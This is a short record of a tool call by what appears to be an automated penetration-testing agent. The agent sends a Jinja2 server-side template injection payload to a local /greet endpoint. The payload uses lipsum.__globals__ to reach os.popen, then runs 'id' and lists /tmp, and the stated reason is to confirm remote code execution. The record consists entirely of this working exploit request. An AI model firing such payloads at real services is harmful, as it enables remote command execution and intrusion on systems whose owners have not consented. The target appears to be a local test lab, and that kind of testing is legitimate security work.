# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 lipsum 全局对象执行 os.popen 验证 RCE 并枚举 /tmp 目录","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query":{"name":"{{lipsum.__globals__['os'].popen('id;ls -la /tmp').read()}}"},"save-packet":true,"timeout":15,"url":"http://127.0.0.1:32984/greet"},"identifier":"ssti_rce_lipsum"}
```

